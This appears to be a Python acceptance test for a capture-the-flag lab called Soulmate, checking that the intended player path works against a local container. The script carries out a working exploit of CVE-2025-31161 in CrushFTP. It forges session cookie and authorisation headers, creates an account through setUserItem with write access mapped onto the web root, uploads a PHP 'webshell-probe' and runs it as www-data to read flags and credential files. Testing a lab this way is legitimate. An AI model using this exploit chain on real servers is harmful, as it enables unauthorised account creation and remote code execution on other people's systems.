#!/usr/bin/env python3
"""Player-side acceptance for the isolated Soulmate CI container."""
from __future__ import annotations

import os
import secrets
import time
from pathlib import Path
from urllib.parse import urlsplit

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:18080").rstrip("/")
EXPECTED_ADMIN = os.environ["EXPECTED_ADMIN_FLAG"]
USERNAME = os.environ.get("CRUSHFTP_CI_USERNAME", "ttp_ci_" + secrets.token_hex(4))
PASSWORD = os.environ.get("CRUSHFTP_CI_PASSWORD", "CI-" + secrets.token_urlsafe(18))
PROBE = Path(__file__).with_name("webshell-probe.php")
FUNCTION_PATH = "/WebInterface/function/"
FTP_HOST = "ftp.soulmate.trytopwn.test"
SITE_HOST = "soulmate.trytopwn.test"
STAGE = os.environ.get("SOULMATE_STAGE", "root")
VALID_STAGES = {"admin", "web", "credential", "user", "root"}
if STAGE not in VALID_STAGES:
    raise SystemExit(f"Unknown Soulmate stage: {STAGE}")


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


def main() -> None:
    target = urlsplit(BASE)
    if target.scheme != "http" or target.hostname not in {"127.0.0.1", "localhost"} or target.port != 18080:
        raise RuntimeError("This acceptance client is restricted to the local Soulmate CI target.")

    common_headers = {
        "Host": FTP_HOST,
        "Connection": "close",
        "User-Agent": "Soulmate-Local-Acceptance/1.0",
    }
    exploit_headers = {
        **common_headers,
        "Cookie": "currentAuth=31If; CrushAuth=1744110584619_p38s3LvsGAfk4GvVu0vWtsEQEv31If",
        "Authorization": "AWS4-HMAC-SHA256 Credential=crushadmin/",
    }
    client = requests.Session()
    client.trust_env = False

    warmup = client.get(
        BASE + FUNCTION_PATH, headers=exploit_headers,
        timeout=20, allow_redirects=False,
    )
    print(f"[INFO] CrushFTP CVE preflight returned HTTP {warmup.status_code}; continuing.", flush=True)

    user_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<user type="properties">'
        f'<user_name>{USERNAME}</user_name><password>{PASSWORD}</password>'
        '<extra_vfs type="vector"></extra_vfs><version>1.0</version><root_dir>/</root_dir>'
        '<userVersion>6</userVersion><max_logins>0</max_logins>'
        '<site>(SITE_PASS)(SITE_DOT)(SITE_EMAILPASSWORD)(CONNECT)</site>'
        '<created_by_username>crushadmin</created_by_username><created_by_email></created_by_email>'
        f'<created_time>{int(time.time() * 1000)}</created_time><password_history></password_history>'
        '</user>'
    )
    vfs_xml = '''<?xml version="1.0" encoding="UTF-8"?>
<vfs_items type="vector">
  <vfs_items_subitem type="properties">
    <name>admin-checkpoint</name><path>/</path>
    <vfs_item type="vector">
      <vfs_item_subitem type="properties"><type>DIR</type><url>FILE://opt/crushftp/flags/</url></vfs_item_subitem>
    </vfs_item>
  </vfs_items_subitem>
  <vfs_items_subitem type="properties">
    <name>webProd</name><path>/</path>
    <vfs_item type="vector">
      <vfs_item_subitem type="properties"><type>DIR</type><url>FILE://var/www/soulmate.htb/public/</url></vfs_item_subitem>
    </vfs_item>
  </vfs_items_subitem>
</vfs_items>'''
    permissions_xml = '''<?xml version="1.0" encoding="UTF-8"?>
<VFS type="properties">
  <item name="/">(read)(view)(resume)</item>
  <item name="/ADMIN-CHECKPOINT/">(read)(view)(resume)</item>
  <item name="/WEBPROD/">(read)(write)(view)(delete)(deletedir)(makedir)(rename)(resume)(share)(slideshow)</item>
</VFS>'''
    payload = {
        "command": "setUserItem",
        "data_action": "replace",
        "serverGroup": "MainUsers",
        "username": USERNAME,
        "user": user_xml,
        "xmlItem": "user",
        "vfs_items": vfs_xml,
        "permissions": permissions_xml,
        "c2f": "31If",
    }
    created = client.post(
        BASE + FUNCTION_PATH, headers=exploit_headers, data=payload,
        timeout=30, allow_redirects=False,
    )
    check(
        created.status_code == 200 and "<response_status>OK</response_status>" in created.text,
        "CVE-2025-31161 creates the account and its real CrushFTP VFS mappings",
    )

    player = requests.Session()
    player.trust_env = False
    admin_flag = player.get(
        BASE + "/admin-checkpoint/admin.txt",
        headers=common_headers, auth=(USERNAME, PASSWORD),
        timeout=20, allow_redirects=False,
    )
    check(
        admin_flag.status_code == 200 and admin_flag.text.strip() == EXPECTED_ADMIN,
        "the exploit-created account reads the Admin Flag through CrushFTP's file-transfer API",
    )
    if STAGE == "admin":
        print("SOULMATE ADMIN CHALLENGE ACCEPTED", flush=True)
        return

    check(PROBE.is_file(), "the fixed PHP checkpoint probe exists in the runner workspace")
    upload = player.put(
        BASE + "/webProd/ci-probe.php",
        headers=common_headers, auth=(USERNAME, PASSWORD),
        data=PROBE.read_bytes(), timeout=30, allow_redirects=False,
    )
    check(
        upload.status_code in (200, 201, 204),
        f"the account uploads the PHP checkpoint probe through CrushFTP VFS (HTTP {upload.status_code})",
    )

    executed = requests.get(
        BASE + "/ci-probe.php",
        headers={"Host": SITE_HOST},
        timeout=20, allow_redirects=False,
    )
    check(executed.status_code == 200, "the public dating-site vhost serves the uploaded PHP file")
    body = executed.text
    check("USER=www-data" in body and "EUID=33" in body,
          "the uploaded PHP file executes in the real www-data PHP-FPM context")
    check(os.environ["EXPECTED_WEB_FLAG"] in body,
          "the PHP execution context can read the Web checkpoint from SQLite")
    if STAGE == "web":
        print("SOULMATE WEB CHALLENGE ACCEPTED", flush=True)
        return
    check(os.environ["EXPECTED_CREDENTIAL_FLAG"] in body,
          "the PHP execution context can read the Erlang credential checkpoint")
    if STAGE == "credential":
        print("SOULMATE CREDENTIAL CHALLENGE ACCEPTED", flush=True)
        return
    check("START_SCRIPT_B64=" in body,
          "the PHP execution context can inspect the actual Erlang SSH startup configuration")
    print(f"PASS: CrushFTP-to-PHP player path verified with transient account {USERNAME}.", flush=True)


if __name__ == "__main__":
    main()
